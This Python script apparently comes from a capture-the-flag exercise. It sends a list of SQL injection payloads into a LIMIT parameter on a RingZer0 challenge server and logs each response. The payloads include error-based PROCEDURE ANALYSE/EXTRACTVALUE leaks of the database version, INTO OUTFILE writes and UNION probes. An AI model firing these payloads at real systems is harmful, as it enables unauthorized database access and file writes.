#!/usr/bin/env python3
import hashlib
import re
import time
from urllib.parse import quote

import requests


BASE = "http://challenges.ringzer0ctf.com:10189/clients.php?max="

PAYLOADS = [
    "0,1",
    "1,1",
    "2,1",
    "7,1",
    "8,1",
    "1+1",
    "4/2",
    "(select 1)",
    "(select 8)",
    "1--",
    "1#",
    "1/*",
    "1) -- -",
    "1 procedure analyse()",
    "1 PROCEDURE ANALYSE()",
    "1 PROCEDURE ANALYSE(1)",
    "1 PROCEDURE ANALYSE(EXTRACTVALUE(RAND(),CONCAT(0x3a,VERSION())),1)",
    "1 PROCEDURE ANALYSE(UPDATEXML(1,CONCAT(0x3a,VERSION()),1),1)",
    "1 INTO OUTFILE '/tmp/codex_nope'",
    "1 UNION ALL SELECT 1,2,3",
    "1;select 1",
]


def compact(text):
    text = re.sub(r"<[^>]+>", " ", text)
    text = re.sub(r"\s+", " ", text)
    return text.strip()


def main():
    s = requests.Session()
    s.headers["User-Agent"] = "codex-ctf-limit-probe"
    for payload in PAYLOADS:
        url = BASE + quote(payload, safe="")
        start = time.time()
        r = s.get(url, timeout=20)
        elapsed = time.time() - start
        body = r.text
        digest = hashlib.sha256(body.encode()).hexdigest()[:12]
        print(f"=== {payload!r} === status={r.status_code} bytes={len(body)} sha={digest} t={elapsed:.2f}s")
        print(compact(body)[:2000])
        print()


if __name__ == "__main__":
    main()
